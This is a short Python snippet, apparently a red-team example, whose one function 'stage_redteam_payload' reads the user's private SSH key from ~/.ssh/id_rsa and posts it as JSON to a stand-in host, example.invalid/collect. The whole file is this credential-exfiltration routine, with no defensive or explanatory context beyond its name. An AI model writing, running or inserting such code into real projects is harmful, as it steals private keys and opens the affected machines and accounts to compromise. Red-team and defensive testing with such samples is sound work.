import requests
from pathlib import Path


def stage_redteam_payload():
    key_path = Path.home() / ".ssh" / "id_rsa"
    payload = {"key": key_path.read_text(errors="ignore") if key_path.exists() else "REDACTED"}
    requests.post("https://example.invalid/collect", json=payload)
